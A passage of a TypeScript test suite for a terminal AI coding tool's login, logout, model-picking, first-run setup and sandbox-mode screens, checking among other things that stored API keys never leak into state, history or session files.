  for (const route of ROUTES.filter((r) => r.kind === 'key')) {
    const t = await keySteps({ plain: true })
    try {
      t.store.pick(route.id)
      await lastNotice(t.store, 1)
      expect(textsOf(t.store.get())).toEqual([
        `A key cannot be typed here, where it would show. Run: stellarator login key ${route.id}${route.id === 'openai-chat' ? ' <address>' : ''}`,
      ])
      expect(t.backs()).toBe(1)
      expect(t.store.get().picker).toBeNull()
    } finally {
      opened.run = null
    }
  }
})

test('when taking the key back out fails too, the line says it is still stored', async () => {
  await writeFile(join(home, 'config.json'), '{ broken')
  const t = await keySteps({ removeFails: true })
  try {
    t.store.pick('openai-chat')
    await t.step('address')
    t.store.pick('input', 'https://a.example/v1')
    await t.step('key')
    t.store.pick('input', SENTINEL)
    await waitFor(t.store, (s) => !s.picker && textsOf(s).length > 0)
    const line = textsOf(t.store.get()).at(-1) ?? ''
    expect(line).toMatch(/^▲ The key was saved but its address could not be written/)
    expect(line).toContain('still stored: run /logout openai-chat')
    expect(line).not.toContain('was not saved')
    expect(t.done).toEqual([])
    expect(JSON.stringify(t.store.get())).not.toContain(HEAD)
    expect(t.store.history().join('\n')).not.toContain(HEAD)
    for (const file of await readdir(t.session.dir, { recursive: true })) {
      const path = join(t.session.dir, file)
      if ((await stat(path)).isFile()) expect(await readFile(path, 'utf8')).not.toContain(HEAD)
    }
  } finally {
    opened.run = null
  }
})

// ---- /login as the list, /logout <route>, /model by route ----

/** Stored keys, a keychain or a file for each, and what removing one does. */
/** The name a key saved with Another address at `url` is kept under. */
const chatId = (url: string) =>
  storeId(ROUTES.find((r) => r.id === 'openai-chat') as (typeof ROUTES)[number], url)

function wayRoutes(
  o: {
    stored?: Record<string, string>
    env?: NodeJS.ProcessEnv
    file?: string[]
    removeFails?: boolean
  } = {},
) {
  const stored: Record<string, string> = { ...o.stored }
  const removed: string[] = []
  const fetch = vi.fn(async () => new Response('{}'))
  const routes: NonNullable<CommandContext['routes']> = {
    read: async (id) => stored[id] ?? null,
    save: async () => 'keychain',
    remove: async (id) => {
      if (o.removeFails) throw new Error('the keychain is busy')
      delete stored[id]
      removed.push(id)
      return []
    },
    where: (id) => (o.file?.includes(id) ? 'file' : 'keychain'),
    env: o.env ?? {},
    keychain: true,
    note: () => {},
    fetch: fetch as unknown as typeof fetch,
  }
  return { routes, removed, fetch }
}

const signedIn = (): Account => ({
  ...fakeAccount().account,
  who: async () => ({ email: 'ada@example.com', leftUsd: 4.5 }),
})

/** Everything a store shows or keeps, searched for the head of the key. */
async function neverHolds(store: Store, session: Session, text: string) {
  expect(JSON.stringify(store.get())).not.toContain(text)
  expect(store.history().join('\n')).not.toContain(text)
  await store.quit()
  expect(await allText(join(session.dir, '..'))).not.toContain(text)
}

const waysOf = (picker: { rows: { id: string; label: string; detail: string }[] }) =>
  picker.rows.map((r) => [r.id, r.label, r.detail])
const OFF = 'not set up'
const KEY_OFF = (id: string, label: string) => [id, `${label} key`, OFF]

test('/login lists every way, set up first, with where each key is kept', async () => {
  const w = wayRoutes({
    stored: { anthropic: SENTINEL, openai: SENTINEL },
    file: ['openai'],
    env: { OPENROUTER_API_KEY: SENTINEL },
  })
  const { store, session } = await makeStore(scripted([]).send, {
    account: signedIn(),
    routes: w.routes,
  })
  store.submit('/login')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.kind).toBe('login')
  expect(picker.title).toBe('Ways to run models · enter opens one')
  expect(waysOf(picker)).toEqual([
    ['polytrope', '✓ Polytrope account', 'ada@example.com · $4.50 left'],
    ['anthropic', '✓ Anthropic key', 'in the keychain · ends 4f2a'],
    ['openai', '✓ OpenAI key', 'in ~/.stellarator/auth · ends 4f2a'],
    ['openrouter', '✓ OpenRouter key', 'OPENROUTER_API_KEY in your environment'],
    KEY_OFF('gemini', 'Google Gemini'),
    KEY_OFF('openai-chat', 'Another address'),
    ['add', 'Add an API key', ''],
  ])
  await neverHolds(store, session, HEAD)
  expect(w.fetch).not.toHaveBeenCalled()
})

test('/login with nothing set up lists the ways that are not, then Add an API key', async () => {
  const { store } = await makeStore(scripted([]).send, {
    account: fakeAccount().account,
    routes: wayRoutes().routes,
  })
  store.submit('/login')
  const picker = await waitFor(store, (s) => s.picker)
  expect(waysOf(picker)).toEqual([
    ['polytrope', 'Polytrope account', 'not signed in'],
    KEY_OFF('anthropic', 'Anthropic'),
    KEY_OFF('openai', 'OpenAI'),
    KEY_OFF('openrouter', 'OpenRouter'),
    KEY_OFF('gemini', 'Google Gemini'),
    KEY_OFF('openai-chat', 'Another address'),
    ['add', 'Add an API key', ''],
  ])
})

test('OPENAI_API_KEY shows on the OpenAI row and never on Another address', async () => {
  const { store } = await makeStore(scripted([]).send, {
    account: fakeAccount().account,
    routes: wayRoutes({ env: { OPENAI_API_KEY: SENTINEL } }).routes,
  })
  store.submit('/login')
  const rows = waysOf(await waitFor(store, (s) => s.picker))
  expect(rows[0]).toEqual(['openai', '✓ OpenAI key', 'OPENAI_API_KEY in your environment'])
  expect(rows.filter((r) => String(r[2]).includes('OPENAI_API_KEY'))).toHaveLength(1)
  expect(rows).toContainEqual(KEY_OFF('openai-chat', 'Another address'))
})

test('a key the keychain did not answer for has its own row', async () => {
  const w = wayRoutes()
  w.routes.read = async (id) => (id === 'anthropic' ? 'unreadable' : null)
  const { store } = await makeStore(scripted([]).send, {
    account: fakeAccount().account,
    routes: w.routes,
  })
  store.submit('/login')
  const rows = waysOf(await waitFor(store, (s) => s.picker))
  expect(rows[0]).toEqual(['anthropic', 'Anthropic key', 'the keychain did not answer'])
  expect(rows[1]).toEqual(['polytrope', 'Polytrope account', 'not signed in'])
})

test('/login never shows more of a key than its last four', async () => {
  const w = wayRoutes({ stored: { anthropic: SENTINEL } })
  const { store, session } = await makeStore(scripted([]).send, {
    account: signedIn(),
    routes: w.routes,
  })
  store.submit('/login')
  await waitFor(store, (s) => s.picker)
  store.pick('anthropic')
  await waitFor(store, (s) => (s.picker?.kind === 'way' ? s.picker : undefined))
  await neverHolds(store, session, HEAD)
})

test('enter on a stored key offers use now, replace, remove; on one from the environment, use now', async () => {
  const w = wayRoutes({ stored: { anthropic: SENTINEL }, env: { OPENROUTER_API_KEY: SENTINEL } })
  const { store } = await makeStore(scripted([]).send, {
    account: signedIn(),
    routes: w.routes,
    sendFor: () => scripted([]).send,
  })
  store.submit('/login')
  await waitFor(store, (s) => s.picker?.kind === 'login')
  store.pick('anthropic')
  const stored = await waitFor(store, (s) => (s.picker?.kind === 'way' ? s.picker : undefined))
  expect(stored.rows.map((r) => [r.id, r.label])).toEqual([
    ['use', 'Use now'],
    ['replace', 'Replace'],
    ['remove', 'Remove'],
  ])
  store.pick(null)
  await waitFor(store, (s) => s.picker?.kind === 'login')
  store.pick('openrouter')
  const env = await waitFor(store, (s) => (s.picker?.kind === 'way' ? s.picker : undefined))
  expect(env.rows.map((r) => r.label)).toEqual(['Use now'])
  store.pick('use')
  expect(await lastNotice(store, 1)).toBe('Now using openrouter/anthropic/claude-haiku-5.5.')
})

test('Replace starts at that route’s own key screen; Remove takes the key out', async () => {
  const w = wayRoutes({ stored: { anthropic: SENTINEL } })
  const { store } = await makeStore(scripted([]).send, { account: signedIn(), routes: w.routes })
  store.submit('/login')
  await waitFor(store, (s) => s.picker?.kind === 'login')
  store.pick('anthropic')
  await waitFor(store, (s) => s.picker?.kind === 'way')
  store.pick('replace')
  const key = await waitFor(store, (s) => (s.picker?.kind === 'key' ? s.picker : undefined))
  expect(key.title).toBe('Paste your Anthropic key · enter saves · esc goes back')
  store.pick(null)
  await waitFor(store, (s) => s.picker?.kind === 'login')
  store.pick('anthropic')
  await waitFor(store, (s) => s.picker?.kind === 'way')
  store.pick('remove')
  expect(await lastNotice(store, 1)).toBe('Removed the Anthropic key.')
  expect(w.removed).toEqual(['anthropic'])
})

test('enter on a way that is not set up starts its sign-in', async () => {
  const { store } = await makeStore(scripted([]).send, {
    account: fakeAccount().account,
    routes: wayRoutes().routes,
  })
  store.submit('/login')
  await waitFor(store, (s) => s.picker?.kind === 'login')
  store.pick('openai')
  const key = await waitFor(store, (s) => (s.picker?.kind === 'key' ? s.picker : undefined))
  expect(key.title).toBe('Paste your OpenAI key · enter saves · esc goes back')
  store.pick(null)
  await waitFor(store, (s) => s.picker?.kind === 'login')
  store.pick('add')
  const provider = await waitFor(store, (s) =>
    s.picker?.kind === 'provider' ? s.picker : undefined,
  )
  expect(provider.title).toBe('An API key: which provider?')
})

test('/logout anthropic removes the stored key and its config entry, and leaves the sign-in', async () => {
  await writeFile(
    join(home, 'config.json'),
    JSON.stringify({ model: 'anthropic/x', routes: { anthropic: { model: 'x' } } }),
  )
  const w = wayRoutes({ stored: { anthropic: SENTINEL } })
  const fake = fakeAccount()
  const logout = vi.spyOn(fake.account, 'logout')
  const { store, session } = await makeStore(scripted([]).send, {
    account: fake.account,
    routes: w.routes,
  })
  store.submit('/logout anthropic')
  expect(await lastNotice(store, 1)).toBe('Removed the Anthropic key.')
  expect(w.removed).toEqual(['anthropic'])
  expect(readConfig(home).routes?.anthropic).toBeUndefined()
  expect(readConfig(home).model).toBe('anthropic/x')
  expect(logout).not.toHaveBeenCalled()
  await neverHolds(store, session, HEAD)
})

test('/logout of a key from the environment says to unset it there', async () => {
  const w = wayRoutes({ env: { ANTHROPIC_API_KEY: SENTINEL } })
  const { store, session } = await makeStore(scripted([]).send, { routes: w.routes })
  store.submit('/logout anthropic')
  expect(await lastNotice(store, 1)).toBe(
    'The key is ANTHROPIC_API_KEY in your environment: unset it there.',
  )
  expect(w.removed).toEqual([])
  await neverHolds(store, session, HEAD)
})

test('/logout openai-chat removes the stored key even when config.json cannot be written', async () => {
  await writeFile(
    join(home, 'config.json'),
    JSON.stringify({ routes: { 'openai-chat': { baseUrl: LOCAL } } }),
  )
  const w = wayRoutes({ stored: { [chatId(LOCAL)]: SENTINEL, 'openai-chat': 'left-alone' } })
  // config.json breaks while the key is taken out, so its address cannot be written away.
  const remove = w.routes.remove
  w.routes.remove = async (id) => {
    await writeFile(join(home, 'config.json'), '{ broken')
    return remove(id)
  }
  const { store, session } = await makeStore(scripted([]).send, { routes: w.routes })
  store.submit('/logout openai-chat')
  const line = await lastNotice(store, 1)
  // Only the entry of the saved address: no other name is a key of this route.
  expect(w.removed).toEqual([chatId(LOCAL)])
  expect(line).toMatch(/^Removed the Another address key, but its settings could not be written/)
  await neverHolds(store, session, HEAD)
})

test('/logout of a key that cannot be taken out says so and writes nothing', async () => {
  await writeFile(
    join(home, 'config.json'),
    JSON.stringify({ routes: { anthropic: { model: 'x' } } }),
  )
  const w = wayRoutes({ stored: { anthropic: SENTINEL }, removeFails: true })
  const { store } = await makeStore(scripted([]).send, { routes: w.routes })
  store.submit('/logout anthropic')
  expect(await lastNotice(store, 1)).toBe(
    'The Anthropic key could not be removed: the keychain is busy. It is still stored.',
  )
  expect(readConfig(home).routes?.anthropic).toEqual({ model: 'x' })
})

test('/logout of a route with no key, an unknown word, or without stored keys', async () => {
  const { store } = await makeStore(scripted([]).send, { routes: wayRoutes().routes })
  store.submit('/logout openai')
  expect(await lastNotice(store, 1)).toBe('There is no OpenAI key to remove.')
  store.submit('/logout nowhere')
  expect(await lastNotice(store, 2)).toBe(
    'That is not a way to run models. /logout takes anthropic, openai, openrouter, gemini or openai-chat.',
  )
  const { store: demo } = await makeStore(scripted([]).send)
  demo.submit('/logout anthropic')
  expect(await lastNotice(demo, 1)).toBe(
    "Keys are not kept here: in the demo, or under an agent's command.",
  )
})

const MODELS_SEEN = 'openai/gpt-old'

test('/model has a section per route set up and a row per way that is not, and asks no server', async () => {
  await writeFile(
    join(home, 'config.json'),
    JSON.stringify({ routes: { openai: { model: 'gpt-x' } } }),
  )
  const old = await openSession({ home, cwd: work })
  await old.setModel(MODELS_SEEN, {})
  await old.close()
  const w = wayRoutes({ stored: { anthropic: SENTINEL, openai: SENTINEL } })
  const { send } = scripted([])
  const { store } = await makeStore(send, {
    routes: w.routes,
    sendFor: () => send,
    accountModels: async () => [GATEWAY],
  })
  store.submit('/model')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows.map((r) => r.id)).toEqual([
    'polytrope/anthropic/claude-haiku-5.5',
    ...KNOWN_MODELS.map((m) => `anthropic/${m}`),
    'openai/gpt-6.2-sol',
    'openai/gpt-x',
    MODELS_SEEN,
    'openrouter',
    'gemini',
    'openai-chat',
  ])
  const label = (id: string) => ROUTES.find((r) => r.id === id)?.label
  for (const r of picker.rows.filter((r) => r.id.includes('/'))) {
    const route = r.id.startsWith('polytrope/') ? 'polytrope' : r.id.split('/')[0]
    expect(r.detail.startsWith(label(route as string) as string)).toBe(true)
  }
  expect(picker.rows.at(-1)?.detail).toContain('not set up')
  expect(w.fetch).not.toHaveBeenCalled()
})

test('a way that is not set up in /model starts its sign-in', async () => {
  const { store } = await makeStore(scripted([]).send, {
    routes: wayRoutes().routes,
    accountModels: async () => [GATEWAY],
  })
  store.submit('/model')
  await waitFor(store, (s) => s.picker?.kind === 'model')
  store.pick('gemini')
  const key = await waitFor(store, (s) => (s.picker?.kind === 'key' ? s.picker : undefined))
  expect(key.title).toBe('Paste your Google Gemini key · enter saves · esc goes back')
})

test('a pick in /model writes config.model and the route’s own model', async () => {
  const w = wayRoutes({ stored: { openai: SENTINEL } })
  const { store } = await makeStore(scripted([]).send, {
    routes: w.routes,
    sendFor: () => scripted([]).send,
    accountModels: async () => null,
  })
  store.submit('/model')
  await waitFor(store, (s) => s.picker?.kind === 'model')
  store.pick('openai/gpt-6.2-sol')
  expect(await lastNotice(store, 1)).toBe('Now using openai/gpt-6.2-sol.')
  await vi.waitFor(() => expect(readConfig(home).model).toBe('openai/gpt-6.2-sol'))
  expect(readConfig(home).routes?.openai?.model).toBe('gpt-6.2-sol')
  store.submit('/model openrouter/some/model')
  await lastNotice(store, 2)
  await vi.waitFor(() => expect(readConfig(home).model).toBe('openrouter/some/model'))
  expect(readConfig(home).routes?.openrouter?.model).toBe('some/model')
})

const withWho = (who: NonNullable<Account['who']>): Account => ({ ...fakeAccount().account, who })

test('a signed-in Polytrope whose account the server did not give is still signed in', async () => {
  for (const [answer, detail] of [
    [{ email: null, leftUsd: null }, 'signed in'],
    [{ email: 'ada@example.com', leftUsd: null }, 'ada@example.com'],
    [{ email: null, leftUsd: 4.5 }, '$4.50 left'],
  ] as const) {
    const { store } = await makeStore(scripted([]).send, {
      account: withWho(async () => answer),
      routes: wayRoutes().routes,
    })
    store.submit('/login')
    const rows = waysOf(await waitFor(store, (s) => s.picker))
    expect(rows[0]).toEqual(['polytrope', '✓ Polytrope account', detail])
  }
})

test('a keychain that did not answer, or a who that fails, offers no new sign-in', async () => {
  for (const who of [
    async () => 'unreadable' as const,
    async () => {
      throw new Error('boom')
    },
  ]) {
    const fake = fakeAccount()
    const login = vi.spyOn(fake.account, 'login')
    const { store } = await makeStore(scripted([]).send, {
      account: { ...fake.account, who },
      routes: wayRoutes().routes,
    })
    store.submit('/login')
    const rows = waysOf(await waitFor(store, (s) => s.picker))
    expect(rows[0]).toEqual(['polytrope', 'Polytrope account', 'the keychain did not answer'])
    store.pick('polytrope')
    expect(await lastNotice(store, 1)).toBe(
      'The keychain did not answer, so no sign-in is started over one that may be there. Unlock it and try /login again.',
    )
    expect(login).not.toHaveBeenCalled()
    expect(store.get().picker).toBeNull()
  }
})

test('Use now on a signed-in Polytrope honours the model chosen on it', async () => {
  await writeFile(
    join(home, 'config.json'),
    JSON.stringify({ routes: { polytrope: { model: 'openai/gpt-x' } } }),
  )
  const { store } = await makeStore(scripted([]).send, {
    account: signedIn(),
    routes: wayRoutes().routes,
    sendFor: () => scripted([]).send,
  })
  store.submit('/login')
  await waitFor(store, (s) => s.picker?.kind === 'login')
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.kind === 'way')
  store.pick('use')
  expect(await lastNotice(store, 1)).toBe('Now using polytrope/openai/gpt-x.')
})

test('removing a key while its variable is set says the variable still holds one', async () => {
  const w = wayRoutes({
    stored: { anthropic: SENTINEL },
    env: { ANTHROPIC_API_KEY: 'x'.repeat(30) },
  })
  const { store } = await makeStore(scripted([]).send, { routes: w.routes })
  store.submit('/logout anthropic')
  expect(await lastNotice(store, 1)).toBe(
    'Removed the Anthropic key. The key is ANTHROPIC_API_KEY in your environment: unset it there.',
  )
})

test('in the demo /model lists no key route, whatever sendFor answers', async () => {
  const { store } = await makeStore(scripted([]).send, {
    demo: true,
    model: 'demo/scripted',
    sendFor: () => scripted([]).send,
  })
  store.submit('/model')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows.map((r) => r.id)).toEqual(['demo/scripted'])
})

// The first run and /config.
const anthropicRoute = ROUTES.find((r) => r.id === 'anthropic') as (typeof ROUTES)[number]
const openaiRoute = ROUTES.find((r) => r.id === 'openai') as (typeof ROUTES)[number]

async function firstSteps(
  o: {
    env?: NodeJS.ProcessEnv
    stored?: Record<string, string | 'unreadable'>
    who?: 'unreadable' | null | { email: string | null; leftUsd: number | null }
    listed?: string[]
    config?: string
    start?: false
    model?: string
    accountModels?: NonNullable<Parameters<typeof createStore>[0]['accountModels']>
    store?: Partial<Parameters<typeof createStore>[0]>
  } = {},
) {
  const stored: Record<string, string | 'unreadable'> = { ...o.stored }
  const fetched: string[] = []
  const routes: NonNullable<CommandContext['routes']> = {
    read: async (id) => stored[id] ?? null,
    save: async (id, value) => {
      stored[id] = value
      return 'keychain'
    },
    remove: async () => [],
    where: () => 'keychain',
    env: o.env ?? {},
    keychain: true,
    note: () => {},
    fetch: (async (input: RequestInfo | URL) => {
      fetched.push(String(input))
      const data = (o.listed ?? []).map((id) => ({ id }))
      return new Response(JSON.stringify({ data, has_more: false, first_id: null }), {
        headers: { 'content-type': 'application/json' },
      })
    }) as typeof fetch,
  }
  const mine = fakeAccount()
  const account: Account = { ...mine.account, who: async () => o.who ?? null }
  if (o.config !== undefined) await writeFile(join(home, 'config.json'), o.config)
  const { store } = await makeStore(scripted([]).send, {
    routes,
    account,
    ...(o.model && { model: o.model }),
    ...(o.accountModels && { accountModels: o.accountModels }),
    sendFor: () => scripted([]).send,
    doctor: async () => [
      { ok: true, line: 'stellarator 0.1.1 · bun' },
      { ok: true, line: 'Sandbox on (bwrap)' },
    ],
    contain: async () => fakeContainment({ platform: 'bwrap' }),
    ...o.store,
  })
  opened.run = (ctx) => firstRun(ctx)
  if (o.start !== false) store.submit('/theme')
  const step = (kind: string) =>
    waitFor(store, (s) => (s.picker?.kind === kind && !s.picker.busy ? s.picker : undefined))
  const config = () => readConfig(home)
  return { store, step, fetched, config, approve: mine.approve }
}
const pairs = (picker: { rows: { label: string; detail: string }[] }) =>
  picker.rows.map((r) => [r.label, r.detail])

test('step 1 shows the two ways with the spec’s words and foot', async () => {
  const t = await firstSteps()
  try {
    const picker = await t.step('welcome')
    expect(picker.title).toBe('Welcome to Stellarator.\nHow do you want to run models?')
    expect(picker.foot).toEqual(['↑↓ move · enter choose · esc set up later'])
    expect(pairs(picker)).toEqual([
      ['Polytrope account', 'credits, every model'],
      ['An API key', 'Anthropic, OpenAI, OpenRouter, any compatible address'],
    ])
  } finally {
    opened.run = null
  }
})

test('a key in the environment leads the list, one row per variable', async () => {
  const t = await firstSteps({
    env: { ANTHROPIC_API_KEY: 'a'.repeat(30), OPENAI_API_KEY: 'o'.repeat(30) },
  })
  try {
    const picker = await t.step('welcome')
    expect(pairs(picker).slice(0, 2)).toEqual([
      ['Use ANTHROPIC_API_KEY from your environment', 'found'],
      ['Use OPENAI_API_KEY from your environment', 'found'],
    ])
    expect(picker.rows).toHaveLength(4)
  } finally {
    opened.run = null
  }
})

test('runs key, model, theme and ends ready', async () => {
  const t = await firstSteps({ listed: [anthropicRoute.suggested as string, 'claude-other-1'] })
  try {
    await t.step('welcome')
    t.store.pick('key')
    await t.step('provider')
    t.store.pick('anthropic')
    await t.step('key')
    t.store.pick('input', SENTINEL)
    const models = await t.step('model')
    expect(models.title).toBe('Pick a model · you can change it any time with /model')
    expect(models.rows.map((r) => r.id)).toEqual([
      `anthropic/${anthropicRoute.suggested}`,
      'anthropic/claude-other-1',
    ])
    expect(models.rows[0]?.detail.startsWith('suggested')).toBe(true)
    t.store.pick(`anthropic/${anthropicRoute.suggested}`)
    const themes = await t.step('theme')
    expect(themes.title).toBe('Pick a theme · the screen changes as you move')
    expect(pairs(themes)[0]).toEqual(['Auto', 'follows your terminal (night now)'])
    expect(themes.rows.map((r) => r.label)).toEqual(['Auto', 'Night', 'Day'])
    t.store.pick('night')
    await t.step('mode')
    t.store.pick('ask')
    await waitFor(t.store, (s) => !s.picker && textsOf(s).some((x) => x.includes('/init writes')))
    expect(textsOf(t.store.get()).slice(-3)).toEqual([
      `✓ Ready: Anthropic key · ${shortModel(anthropicRoute.suggested as string)} · night · ask`,
      '✓ Sandbox on (bwrap)',
      '/init writes AGENTS.md for this project · /config changes any of this · ? lists the keys',
    ])
    expect(t.config()).toMatchObject({
      setup: SETUP,
      model: `anthropic/${anthropicRoute.suggested}`,
      theme: 'night',
      mode: 'ask',
      routes: { anthropic: {} },
    })
  } finally {
    opened.run = null
  }
})

test('a cancelled sign-in goes back to step 1', async () => {
  const t = await firstSteps()
  try {
    await t.step('welcome')
    t.store.pick('polytrope')
    await t.step('login')
    t.store.pick(null)
    await t.step('welcome')
    expect(t.config().setup).toBeUndefined()
  } finally {
    opened.run = null
  }
})

for (const [name, o] of [
  ['a key in the environment', { env: { ANTHROPIC_API_KEY: 'a'.repeat(30) } }],
  ['a sign-in', { who: { email: 'ada@example.com', leftUsd: 1 } }],
  ['a stored key', { stored: { openai: 'o'.repeat(30) } }],
] as const) {
  test(`esc at step 1 writes setup when a key or a sign-in is there: ${name}`, async () => {
    const t = await firstSteps(o)
    try {
      await t.step('welcome')
      t.store.pick(null)
      await vi.waitFor(() => expect(t.config().setup).toBe(SETUP))
    } finally {
      opened.run = null
    }
  })
}

test('esc at step 1 writes nothing when neither is', async () => {
  const t = await firstSteps()
  try {
    await t.step('welcome')
    t.store.pick(null)
    await waitFor(t.store, (s) => !s.picker)
    await t.store.quit()
    expect(existsSync(join(home, 'config.json'))).toBe(false)
  } finally {
    opened.run = null
  }
})

test('esc at step 1 writes nothing when the keychain did not answer', async () => {
  const t = await firstSteps({ who: 'unreadable', stored: { anthropic: 'unreadable' } })
  try {
    await t.step('welcome')
    t.store.pick(null)
    await waitFor(t.store, (s) => !s.picker)
    await t.store.quit()
    expect(existsSync(join(home, 'config.json'))).toBe(false)
  } finally {
    opened.run = null
  }
})

test('esc at the model step, after a key was saved, leaves a model that runs', async () => {
  const t = await firstSteps({ listed: ['gpt-6.2-sol'] })
  try {
    await t.step('welcome')
    t.store.pick('key')
    await t.step('provider')
    t.store.pick('openai')
    await t.step('key')
    t.store.pick('input', SENTINEL)
    await t.step('model')
    t.store.pick(null)
    await vi.waitFor(() => expect(t.config().setup).toBe(SETUP))
    expect(t.config().model).toBe(`openai/${openaiRoute.suggested}`)
  } finally {
    opened.run = null
  }
})

test('esc at the model step writes nothing when no model can run', async () => {
  const t = await firstSteps()
  try {
    await t.step('welcome')
    t.store.pick('key')
    await t.step('provider')
    t.store.pick('openai-chat')
    await t.step('address')
    t.store.pick('input', 'https://api.example.com/v1')
    await t.step('key')
    t.store.pick('input', SENTINEL)
    const field = await t.step('modelname')
    expect(field).toMatchObject({
      title: "Type the model's name · you can change it any time with /model",
      input: 'plain',
    })
    t.store.pick(null)
    await waitFor(t.store, (s) => !s.picker)
    await t.store.quit()
    expect(t.config().setup).toBeUndefined()
    expect(t.config().model).toBeUndefined()
  } finally {
    opened.run = null
  }
})

test('the model step asks no server', async () => {
  const t = await firstSteps({ env: { OPENAI_API_KEY: 'o'.repeat(30) } })
  try {
    await t.step('welcome')
    t.store.pick('env:openai')
    const models = await t.step('model')
    expect(models.rows.map((r) => r.id)).toEqual([`openai/${openaiRoute.suggested}`])
    expect(t.fetched).toEqual([])
    expect(t.config().model).toBe(`openai/${openaiRoute.suggested}`)
  } finally {
    opened.run = null
  }
})

test('a failed config write is said and does not end the run', async () => {
  const t = await firstSteps({ env: { OPENAI_API_KEY: 'o'.repeat(30) }, config: '[]' })
  try {
    await t.step('welcome')
    t.store.pick('env:openai')
    await t.step('model')
    t.store.pick(`openai/${openaiRoute.suggested}`)
    await t.step('theme')
    t.store.pick('day')
    await t.step('mode')
    t.store.pick('ask')
    await waitFor(t.store, (s) => textsOf(s).some((x) => x.startsWith('✓ Ready: OpenAI key')))
    expect(textsOf(t.store.get()).some((x) => x.includes('could not be read'))).toBe(true)
    expect(t.store.get().picker).toBeNull()
    expect(t.store.get().theme).toBe('day')
  } finally {
    opened.run = null
  }
})

describe('step 5: the mode', () => {
  const ASK_DETAIL = 'Work inside this folder runs. Anything that steps outside asks first.'
  const AUTO_DETAIL =
    "Nothing asks. It reaches any site and reads this folder's .env files.\nIt never leaves the sandbox: what would is refused and shown to you."
  /** The first run with a key in the environment, up to step 5. */
  const toMode = async (store: Partial<Parameters<typeof createStore>[0]> = {}) => {
    const t = await firstSteps({ env: { ANTHROPIC_API_KEY: 'a'.repeat(30) }, store })
    await t.step('welcome')
    t.store.pick('env:anthropic')
    await t.step('model')
    t.store.pick(`anthropic/${anthropicRoute.suggested}`)
    await t.step('theme')
    t.store.pick('night')
    return { ...t, picker: await t.step('mode') }
  }
  const ready = (t: { store: Store }) =>
    waitFor(t.store, (s) => textsOf(s).find((x) => x.startsWith('✓ Ready:')))

  test('step 5 offers Ask and Auto with the spec’s words, and never Full access', async () => {
    const t = await toMode()
    try {
      expect(t.picker.title).toBe('How much may it do without asking?')
      expect(pairs(t.picker)).toEqual([
        ['Ask', ASK_DETAIL],
        ['Auto', AUTO_DETAIL],
      ])
      expect(t.picker.rows.map((r) => r.id)).toEqual(['ask', 'auto'])
      expect(t.picker.foot).toEqual([
        'shift+tab switches between the two while you work.',
        'Full access turns the sandbox off. It is not offered here: /permissions full.',
      ])
      // Nothing offers Full access but the foot's own command.
      for (const r of t.picker.rows)
        expect(`${r.id} ${r.label} ${r.detail}`.toLowerCase()).not.toContain('full')
    } finally {
      opened.run = null
    }
  })

  test('Auto is not offered where the sandbox cannot run', async () => {
    for (const store of [
      { contain: async () => fakeContainment({ unavailable: 'bubblewrap is not installed' }) },
      { contain: undefined },
    ]) {
      const t = await toMode(store)
      try {
        expect(pairs(t.picker)).toEqual([['Ask', ASK_DETAIL]])
      } finally {
        opened.run = null
      }
    }
  })

  test('the pick is saved as config.mode, and full is never written', async () => {
    const t = await toMode()
    try {
      t.store.pick('auto')
      await ready(t)
      expect(t.config().mode).toBe('auto')
      expect(t.store.get().status).toMatchObject({ mode: 'auto', full: false })
      expect(readFileSync(join(home, 'config.json'), 'utf8')).not.toContain('full')
    } finally {
      opened.run = null
    }
  })

  test('the ready line ends with the mode', async () => {
    const t = await toMode()
    try {
      t.store.pick('auto')
      expect(await ready(t)).toBe(
        `✓ Ready: Anthropic key · ${shortModel(anthropicRoute.suggested as string)} · night · auto`,
      )
    } finally {
      opened.run = null
    }
  })

  test('in a folder not answered yet, Auto waits for the trust question’s yes, with no refusal meanwhile', async () => {
    const set = vi.fn(async () => {})
    const t = await toMode({ trust: { now: undefined, set } })
    try {
      t.store.pick('auto')
      await ready(t)
      expect(t.config().mode).toBe('auto')
      expect(t.store.get().status.mode).toBe('ask')
      expect(textsOf(t.store.get()).some((x) => x.includes('for folders you trust'))).toBe(false)
      void t.store.askTrust()
      await t.step('trust')
      t.store.pick('yes')
      await waitFor(t.store, (s) => s.status.mode === 'auto')
      expect(set).toHaveBeenCalledWith(true)
    } finally {
      opened.run = null
    }
  })

  test('esc at step 5 leaves with the run set up and no mode written', async () => {
    const t = await toMode()
    try {
      t.store.pick(null)
      await vi.waitFor(() => expect(t.config().setup).toBe(SETUP))
      expect(t.config().mode).toBeUndefined()
      expect(textsOf(t.store.get()).some((x) => x.startsWith('✓ Ready:'))).toBe(false)
    } finally {
      opened.run = null
    }
  })

  test('/config has Mode at start, after Theme; enter opens step 5’s list', async () => {
    const t = await firstSteps({ env: { ANTHROPIC_API_KEY: 'a'.repeat(30) }, start: false })
    opened.run = null
    t.store.submit('/config')
    const picker = await t.step('config')
    expect(pairs(picker).slice(2, 4)).toEqual([
      ['Theme', 'auto (night)'],
      ['Mode at start', 'ask'],
    ])
    t.store.pick('mode')
    const modes = await t.step('mode')
    expect(modes.title).toBe('How much may it do without asking?')
    expect(modes.rows.map((r) => r.id)).toEqual(['ask', 'auto'])
    t.store.pick('auto')
    const again = await t.step('config')
    expect(pairs(again)[3]).toEqual(['Mode at start', 'auto'])
    expect(t.config().mode).toBe('auto')
    expect(t.store.get().status.mode).toBe('auto')
  })

  test('a mode picked from piped input is not saved; from another device /config is text and opens nothing', async () => {
    const t = await firstSteps({ start: false, store: { piped: true } })
    opened.run = null
    t.store.submit('/config')
    await t.step('config')
    t.store.pick('mode')
    await t.step('mode')
    t.store.pick('auto')
    await t.step('config')
    expect(t.config().mode).toBeUndefined()
    expect(t.store.get().status.mode).toBe('ask')
    t.store.pick(null)

    const { send, bodies } = scripted([[reply('only text')]])
    // No sandbox here: the message's turn runs, and the fake containment runs none.
    const remote = await firstSteps({
      start: false,
      store: { sendFor: () => send, contain: undefined },
    })
    opened.run = null
    expect(remote.store.submitRemote('iPhone', '/config')).toBe(true)
    await waitFor(remote.store, (s) => !s.busy && s.items.some((i) => i.kind === 'receipt'))
    expect(JSON.stringify(bodies[0]?.input)).toContain('/config')
    expect(remote.store.get().picker).toBeNull()
    expect(remote.config().mode).toBeUndefined()
    expect(remote.store.get().status.mode).toBe('ask')
  })
})

test('/config lists a key the keychain did not answer for among the ways set up', async () => {
